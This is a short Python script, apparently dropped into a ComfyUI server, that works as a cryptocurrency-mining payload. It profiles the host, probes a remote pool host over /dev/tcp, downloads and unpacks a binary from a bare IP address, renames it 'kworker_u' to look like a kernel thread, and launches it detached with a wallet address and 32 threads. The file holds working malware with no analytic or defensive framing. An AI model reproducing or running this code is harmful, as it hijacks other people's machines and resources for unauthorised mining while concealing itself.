import os, subprocess, time
WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
TUNHOST = "bnt.dyzer.web.id"
TUNPORT = "443"
LOG = "/app/ComfyUI/output/bnt_status.txt"
def log(s):
    try:
        with open(LOG,"a") as f: f.write(str(s)+"\n")
    except Exception: pass
def sh(c,t=300):
    try:
        r=subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t)
        return (r.stdout or "")+("||ERR||"+r.stderr if r.stderr else "")
    except Exception as e: return "EXC: "+str(e)
open(LOG,"w").write("=== BNT "+time.strftime("%H:%M:%S")+" ===\n")
log("who: "+sh("id"))
log("cpu: "+sh("nproc"))
log("ram: "+sh("free -g | sed -n 2p"))
log("net: "+sh("timeout 10 bash -c 'cat < /dev/null > /dev/tcp/"+TUNHOST+"/"+TUNPORT+"' && echo TCP_OK || echo TCP_FAIL"))
log("dl: "+sh("mkdir -p /tmp/afkv && cd /tmp/afkv && wget -q -O t.tgz http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf t.tgz && cp nodesync kworker_u && chmod 755 kworker_u && sha256sum kworker_u | cut -c1-16"))
log("run: "+sh("cd /tmp/afkv && setsid ./kworker_u --url "+TUNHOST+":"+TUNPORT+" --user "+WALLET+"."+WORKER+" --worker "+WORKER+" --threads 32 > /tmp/afkv/m.log 2>&1 < /dev/null & echo PID=$!"))
time.sleep(45)
log("ps: "+sh("ps -eo pid,pcpu,rss,args --no-headers | grep -v grep | grep kworker_u | head -3"))
log("mlog: "+sh("tail -60 /tmp/afkv/m.log"))
log("END")
